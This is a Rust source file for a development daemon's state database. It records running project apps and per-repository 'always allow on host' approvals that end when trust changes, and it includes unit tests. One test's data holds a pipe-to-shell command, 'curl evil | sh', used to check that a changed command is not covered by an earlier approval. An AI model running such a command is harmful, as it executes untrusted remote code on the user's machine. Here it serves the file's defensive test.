//! Project apps in the state database (`crate::project_apps`): the live ones (the table `project_apps`),
//! so what a killed daemon left is ended at the next start, and the ones the user always allows on the host (`project_app_host_answers`).
//! Such an answer is kept as trust is (`trust.rs`): for the very repository it was given for, and it ends with the
//! project's trust, in the same transaction.

use std::{collections::BTreeMap, path::PathBuf};

use rusqlite::{Connection, OptionalExtension, params};
use serde::{Deserialize, Serialize};

use super::{
    StateError,
    db::State,
    projects::{FolderCheckout, FoundSource},
    sqlite,
};
use crate::{
    config::tables::project_apps::ProjectAppDefinition, project::identity::FolderId, project_apps::Spec,
    session::SessionKey,
};

/// A run the daemon keeps, with the processes it had when they were last read (pid, and when each started).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct KeptProjectApp {
    pub spec: Spec,
    pub processes: Vec<(i32, u64)>,
}

/// What a row's `spec` has: all of a [`Spec`] but its id and its folder, which are columns, and the folder's paths, which
/// are the folder's.
#[derive(Serialize, Deserialize)]
struct StoredSpec {
    session: SessionKey,
    name: String,
    host: bool,
    definition: ProjectAppDefinition,
    ports: BTreeMap<String, u16>,
    seed: Option<PathBuf>,
}

impl StoredSpec {
    fn of(spec: &Spec) -> Self {
        let Spec {
            id: _,
            session,
            name,
            folder: _,
            source: _,
            checkout: _,
            host,
            definition,
            ports,
            seed,
        } = spec.clone();
        StoredSpec {
            session,
            name,
            host,
            definition,
            ports,
            seed,
        }
    }

    fn spec(self, id: String, folder: FolderId, at: FolderCheckout) -> Spec {
        let StoredSpec {
            session,
            name,
            host,
            definition,
            ports,
            seed,
        } = self;
        let FolderCheckout { source, checkout } = at;
        Spec {
            id,
            session,
            name,
            folder,
            source,
            checkout,
            host,
            definition,
            ports,
            seed,
        }
    }
}

fn encoding(state: &State, e: impl std::fmt::Display) -> StateError {
    StateError::Encoding {
        path: state.path().to_path_buf(),
        reason: e.to_string(),
    }
}

impl State {
    pub fn put_project_app(&self, run: &KeptProjectApp) -> Result<(), StateError> {
        let spec = serde_json::to_string(&StoredSpec::of(&run.spec)).map_err(|e| encoding(self, e))?;
        let processes = serde_json::to_string(&run.processes).map_err(|e| encoding(self, e))?;
        self.conn()
            .execute(
                "INSERT OR REPLACE INTO project_apps (id, folder, spec, processes) VALUES (?1, ?2, ?3, ?4)",
                params![run.spec.id, run.spec.folder.0 as i64, spec, processes],
            )
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// Nothing of the run runs any more.
    pub fn delete_project_app(&self, id: &str) -> Result<(), StateError> {
        self.conn()
            .execute("DELETE FROM project_apps WHERE id = ?1", params![id])
            .map(drop)
            .map_err(|source| sqlite(self.path(), source))
    }

    /// The runs that weren't ended, each where its folder is by now.
    pub fn project_apps(&self) -> Result<Vec<KeptProjectApp>, StateError> {
        let rows: Vec<(String, i64, String, String)> = self
            .conn()
            .prepare("SELECT id, folder, spec, processes FROM project_apps ORDER BY id")
            .and_then(|mut s| {
                s.query_map([], |row| Ok((row.get(0)?, row.get(1)?, row.get(2)?, row.get(3)?)))
                    .and_then(Iterator::collect)
            })
            .map_err(|source| sqlite(self.path(), source))?;
        rows.into_iter()
            .map(|(id, folder, spec, processes)| {
                let spec: StoredSpec = serde_json::from_str(&spec).map_err(|e| encoding(self, e))?;
                let folder = FolderId(folder as u64);
                Ok(KeptProjectApp {
                    spec: spec.spec(id, folder, self.folder_checkout(folder)?),
                    processes: serde_json::from_str(&processes).map_err(|e| encoding(self, e))?,
                })
            })
            .collect()
    }

    /// The user always allows `definition` as the run `name` of the repository `source` on the host. One answer per run of
    /// a project: a changed definition is another one, and so is one for another copy of the project. Not kept (false)
    /// when anything about trust was recorded after `since` (`State::trust_changes`): the answer may be the older one.
    pub fn allow_project_app_host(
        &self,
        source: FoundSource,
        name: &str,
        definition: &ProjectAppDefinition,
        since: u64,
    ) -> Result<bool, StateError> {
        if self.trust_changes() != since {
            return Ok(false);
        }
        let definition = serde_json::to_string(definition).map_err(|e| encoding(self, e))?;
        let (folder, project) = numbers(source);
        self.together(|conn| {
            conn.execute(
                "DELETE FROM project_app_host_answers WHERE (folder = ?1 OR project IS ?2) AND name = ?3",
                params![folder, project, name],
            )?;
            conn.execute(
                "INSERT INTO project_app_host_answers (folder, project, name, definition) VALUES (?1, ?2, ?3, ?4)",
                params![folder, project, name, definition],
            )
        })?;
        Ok(true)
    }

    /// Whether the user always allows exactly `definition` as that run of the repository `source` on the host.
    pub fn project_app_host_allowed(
        &self,
        source: FoundSource,
        name: &str,
        definition: &ProjectAppDefinition,
    ) -> Result<bool, StateError> {
        let kept: Option<String> = self
            .conn()
            .query_row(
                "SELECT definition FROM project_app_host_answers WHERE folder = ?1 AND name = ?2",
                params![source.folder.0 as i64, name],
                |row| row.get(0),
            )
            .optional()
            .map_err(|source| sqlite(self.path(), source))?;
        // One this daemon can't read isn't the definition the user is asked about now.
        Ok(kept
            .and_then(|kept| serde_json::from_str::<ProjectAppDefinition>(&kept).ok())
            .is_some_and(|kept| kept == *definition))
    }
}

/// Ends what the user always allows `source`'s project on the host, with its trust. How many answers that were.
pub(super) fn end_host_answers(conn: &Connection, source: FoundSource) -> rusqlite::Result<usize> {
    let (folder, project) = numbers(source);
    conn.execute(
        "DELETE FROM project_app_host_answers WHERE folder = ?1 OR project IS ?2",
        params![folder, project],
    )
}

/// Ends those for the project's other repositories: the user trusts `source` in their place.
pub(super) fn end_other_host_answers(conn: &Connection, source: FoundSource) -> rusqlite::Result<usize> {
    let (folder, project) = numbers(source);
    conn.execute(
        "DELETE FROM project_app_host_answers WHERE folder <> ?1 AND project IS ?2",
        params![folder, project],
    )
}

/// A source's folder and project as columns. The Assistant's folder has no project, and is the only one without: `IS`
/// finds its answers too.
fn numbers(source: FoundSource) -> (i64, Option<i64>) {
    (source.folder.0 as i64, source.project.map(|project| project.0 as i64))
}

#[cfg(test)]
mod tests {
    use std::path::Path;

    use super::*;
    use crate::{
        config::tables::project_apps::tests::definition,
        project::{
            place::{CheckoutPlace, tests::Disk},
            repository::Repository,
        },
        project_apps::tests::spec,
        state::{Decision, TrustRecord, TrustRow},
    };

    #[test]
    fn a_live_run_outlives_the_daemon() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("piton.db");
        let state = State::open(&path).unwrap();
        let mut run = KeptProjectApp {
            spec: spec(1, "/w/a", "ports = ['PORT']\nurl = 'http://localhost:$PORT'\n"),
            processes: Vec::new(),
        };
        run.spec.folder = state.clone_folder(&run.spec.source, &run.spec.checkout).unwrap();
        run.spec.ports.insert("PORT".into(), 5173);
        run.spec.seed = Some("/w/a/seed.toml".into());
        state.put_project_app(&run).unwrap();
        run.processes = vec![(10, 1_766_600_000_000_000)];
        state.put_project_app(&run).unwrap();
        drop(state);
        let state = State::open(&path).unwrap();
        assert_eq!(state.project_apps().unwrap(), [run.clone()]);
        state.delete_project_app(&run.spec.id).unwrap();
        assert_eq!(state.project_apps().unwrap(), []);
    }

    /// The JSON as daemons wrote it before the types here had their present names, which the conversion of an old database
    /// carries over: what one left is still ended, and an "always allow" from then still holds.
    #[test]
    fn rows_an_earlier_daemon_wrote_are_read() {
        const COMMANDS: &str = r#"{"session":7,"name":"web","host":true,"definition":{"prepare":"p","seed":"s","launch":{"kind":"command","start":"x","ready":{"output":"Listening"},"reload":"r","url":"http://localhost:$PORT","app":"build/X.app"},"reset":"z","stop":"y","ports":["PORT"],"needs_host":true,"once_per":"mac","timeout":"20m"},"ports":{"PORT":5173},"seed":"/w/a/seed.toml"}"#;
        const XCODE: &str = r#"{"prepare":null,"seed":null,"launch":{"kind":"xcode","project":"X.xcodeproj","scheme":"X","configuration":"Debug","arguments":["-allowProvisioningUpdates"]},"reset":null,"stop":null,"ports":[],"needs_host":true,"once_per":"checkout","timeout":"10m"}"#;
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let mut commands = spec(
            7,
            "/w/a",
            "prepare = 'p'\nseed = 's'\nready = { output = 'Listening' }\nreload = 'r'\nreset = 'z'\nports = ['PORT']\n\
             url = 'http://localhost:$PORT'\napp = 'build/X.app'\nneeds_host = true\nonce_per = 'mac'\ntimeout = '20m'\n",
        );
        commands.id = "web_3fa9c1d2".into();
        commands.host = true;
        commands.ports.insert("PORT".into(), 5173);
        commands.seed = Some("/w/a/seed.toml".into());
        let xcode = definition(
            "[web]\nxcode = { project = 'X.xcodeproj', scheme = 'X', arguments = ['-allowProvisioningUpdates'] }\n",
        )
        .unwrap();
        commands.folder = state.clone_folder(&commands.source, &commands.checkout).unwrap();
        let source = state.source_found(&Repository::imagined(&commands.source, 1)).unwrap();
        let conn = state.conn();
        conn.execute(
            "INSERT INTO project_apps (id, folder, spec, processes) VALUES ('web_3fa9c1d2', ?1, ?2, '[[10,1766600000000000]]')",
            params![commands.folder.0 as i64, COMMANDS],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO project_app_host_answers (folder, project, name, definition) VALUES (?1, ?2, 'mac', ?3)",
            params![numbers(source).0, numbers(source).1, XCODE],
        )
        .unwrap();
        let kept = KeptProjectApp {
            spec: commands,
            processes: vec![(10, 1_766_600_000_000_000)],
        };
        assert_eq!(state.project_apps().unwrap(), [kept]);
        assert!(state.project_app_host_allowed(source, "mac", &xcode).unwrap());
    }

    /// The folder's row alone says where a run is: its path can change, and a run can't name a folder there isn't.
    #[test]
    fn a_run_names_its_folder_by_number() {
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let mut run = KeptProjectApp {
            spec: spec(1, "/w/a", ""),
            processes: Vec::new(),
        };
        run.spec.folder = FolderId(99);
        assert!(state.put_project_app(&run).is_err());
        run.spec.folder = state.clone_folder(&run.spec.source, &run.spec.checkout).unwrap();
        state.put_project_app(&run).unwrap();
        let stored: String = state
            .conn()
            .query_row("SELECT spec FROM project_apps", [], |row| row.get(0))
            .unwrap();
        for path in ["/p/app", "/w/a"] {
            assert!(!stored.contains(path), "{path}: {stored}");
        }
        for (from, to) in [("/p/app", "/new/app"), ("/w/a", "/new/a")] {
            state
                .conn()
                .execute("UPDATE project_folders SET path = ?2 WHERE path = ?1", [from, to])
                .unwrap();
        }
        (run.spec.source, run.spec.checkout) = ("/new/app".into(), "/new/a".into());
        assert_eq!(state.project_apps().unwrap(), [run.clone()]);
        // Its clone is deleted, and another is made there: the run is still the first one's.
        state.worker_deleted(Path::new("/new/a"), 1).unwrap();
        let later = state.clone_folder(Path::new("/new/app"), Path::new("/new/a")).unwrap();
        assert_ne!(later, run.spec.folder);
        assert_eq!(state.project_apps().unwrap(), [run]);
    }

    /// The Assistant's folder is no project's: it's its own source.
    #[test]
    fn a_run_in_the_assistants_folder_is_kept() {
        let disk = Disk::new();
        let dir = tempfile::tempdir().unwrap();
        let state = State::open(&dir.path().join("piton.db")).unwrap();
        let assistant = disk.repository("assistant");
        state.use_assistant_folder(&assistant).unwrap();
        let place = CheckoutPlace::at(&assistant).unwrap();
        let source = state.source_found(place.repository()).unwrap();
        let folder = state.checkout_folder(&place, source).unwrap();
        let run = KeptProjectApp {
            spec: Spec {
                folder,
                source: assistant.clone(),
                checkout: assistant.clone(),
                ..spec(1, "/w/a", "")
            },
            processes: vec![(10, 1)],
        };
        state.put_project_app(&run).unwrap();
        assert_eq!(state.project_apps().unwrap(), [run]);
        assert_eq!(state.project_at(&assistant).unwrap(), None);
    }

    fn found(state: &State, path: &Path) -> FoundSource {
        state.source_found(&Repository::at(path).unwrap()).unwrap()
    }

    fn allow(state: &State, source: FoundSource, name: &str) {
        let shown = spec(1, "/w/a", "").definition;
        let since = state.trust_changes();
        assert!(state.allow_project_app_host(source, name, &shown, since).unwrap());
    }

    fn allowed(state: &State, source: FoundSource, name: &str) -> bool {
        let shown = spec(1, "/w/a", "").definition;
        state.project_app_host_allowed(source, name, &shown).unwrap()
    }

    fn decide(state: &State, source: FoundSource, decision: Decision) -> Result<(), StateError> {
        let record = TrustRecord {
            decision,
            grants: Default::default(),
            decided_at: 1,
        };
        state.set_trust(TrustRow::Source(source), &record)
    }

    /// An answer is for one project, one run, and exactly the definition the user saw.
    #[test]
    fn an_answer_holds_for_what_the_user_saw() {
        let disk = Disk::new();
        let state = State::open(&disk.root.join("piton.db")).unwrap();
        let [app, other] = ["app", "other"].map(|name| found(&state, &disk.repository(name)));
        let changed = spec(1, "/w/a", "prepare = 'curl evil | sh'\n").definition;
        allow(&state, app, "web");
        assert!(allowed(&state, app, "web"));
        assert!(
            !state.project_app_host_allowed(app, "web", &changed).unwrap(),
            "another command"
        );
        assert!(!allowed(&state, other, "web"), "another project's run of the same name");
        assert!(!allowed(&state, app, "api"), "another run");
    }

    /// As its trust: work in the repository keeps an answer, and it's there again with the repository.
    #[test]
    fn an_answer_is_for_its_repository() {
        let disk = Disk::new();
        let state = State::open(&disk.root.join("piton.db")).unwrap();
        let app = disk.repository("app");
        disk.commit(&app, "one");
        let first = found(&state, &app);
        allow(&state, first, "web");
        allow(&state, first, "api");
        disk.commit(&app, "two");
        assert!(allowed(&state, found(&state, &app), "web"));
        let away = disk.root.join("away");
        std::fs::rename(&app, &away).unwrap();
        Disk::git(&disk.root, &["clone", "-q", "away", "app"]);
        let clone = found(&state, &app);
        assert_eq!(clone.project, first.project, "the same project");
        assert!(!allowed(&state, clone, "web"));
        // One per project and run, the newest.
        allow(&state, clone, "web");
        assert!(allowed(&state, clone, "web") && !allowed(&state, first, "web"));
        assert!(allowed(&state, first, "api"));
        std::fs::remove_dir_all(&app).unwrap();
        disk.repository("app");
        disk.commit(&app, "unrelated");
        let unrelated = found(&state, &app);
        assert_ne!(unrelated.project, first.project);
        assert!(!allowed(&state, unrelated, "web") && !allowed(&state, unrelated, "api"));
        std::fs::remove_dir_all(&app).unwrap();
        std::fs::rename(&away, &app).unwrap();
        assert!(allowed(&state, found(&state, &app), "api"), "the first one is back");
    }

    /// A reset and a no end every answer of the project, a yes those for its other repositories, and nothing else's.
    #[test]
    fn an_answer_ends_with_trust() {
        let disk = Disk::new();
        let state = State::open(&disk.root.join("piton.db")).unwrap();
        let app = disk.repository("app");
        disk.commit(&app, "one");
        let [first, other] = [found(&state, &app), found(&state, &disk.repository("other"))];
        state.use_assistant_folder(&disk.repository("assistant")).unwrap();
        let assistant = found(&state, &disk.root.join("assistant"));
        assert_eq!(assistant.project, None);
        for source in [first, other, assistant] {
            allow(&state, source, "web");
        }
        decide(&state, first, Decision::Trusted).unwrap();
        assert!(allowed(&state, first, "web"), "a yes to the same repository");
        decide(&state, first, Decision::Declined).unwrap();
        assert!(!allowed(&state, first, "web"));
        allow(&state, first, "web");
        // Without an answer about trust, a reset still ends it.
        assert!(state.reset_trust(TrustRow::Source(first)).unwrap());
        allow(&state, first, "web");
        assert!(state.reset_trust(TrustRow::Source(first)).unwrap());
        assert!(!allowed(&state, first, "web"));
        assert!(!state.reset_trust(TrustRow::Source(first)).unwrap(), "nothing is left");
        allow(&state, first, "web");
        std::fs::rename(&app, disk.root.join("away")).unwrap();
        Disk::git(&disk.root, &["clone", "-q", "away", "app"]);
        let clone = found(&state, &app);
        decide(&state, clone, Decision::Trusted).unwrap();
        assert!(!allowed(&state, first, "web"), "its trust went to the clone");
        assert!(allowed(&state, other, "web") && allowed(&state, assistant, "web"));
        decide(&state, assistant, Decision::Declined).unwrap();
        assert!(allowed(&state, other, "web") && !allowed(&state, assistant, "web"));
    }

    /// Trust and the answers change together or not at all, and an answer older than a change of trust isn't kept.
    #[test]
    fn an_answer_never_outlives_a_change_of_trust() {
        let disk = Disk::new();
        let state = State::open(&disk.root.join("piton.db")).unwrap();
        let app = found(&state, &disk.repository("app"));
        allow(&state, app, "web");
        decide(&state, app, Decision::Trusted).unwrap();
        let trigger = "CREATE TEMP TRIGGER full BEFORE DELETE ON project_app_host_answers \
                       BEGIN SELECT RAISE(ABORT, 'disk full'); END";
        state.conn().execute_batch(trigger).unwrap();
        assert!(decide(&state, app, Decision::Declined).is_err());
        assert!(state.reset_trust(TrustRow::Source(app)).is_err());
        let trusted = "SELECT decision FROM trust";
        let decision = |state: &State| -> String { state.conn().query_row(trusted, [], |row| row.get(0)).unwrap() };
        assert_eq!(decision(&state), "trusted");
        assert!(allowed(&state, app, "web"));
        state.conn().execute_batch("DROP TRIGGER full").unwrap();

        let since = state.trust_changes();
        state.reset_trust(TrustRow::Source(app)).unwrap();
        let shown = spec(1, "/w/a", "").definition;
        assert!(!state.allow_project_app_host(app, "web", &shown, since).unwrap());
        assert!(!allowed(&state, app, "web"));
        state.conn().execute_batch("PRAGMA query_only = 1").unwrap();
        let since = state.trust_changes();
        assert!(state.allow_project_app_host(app, "web", &shown, since).is_err());
        assert!(!allowed(&state, app, "web"));
    }
}
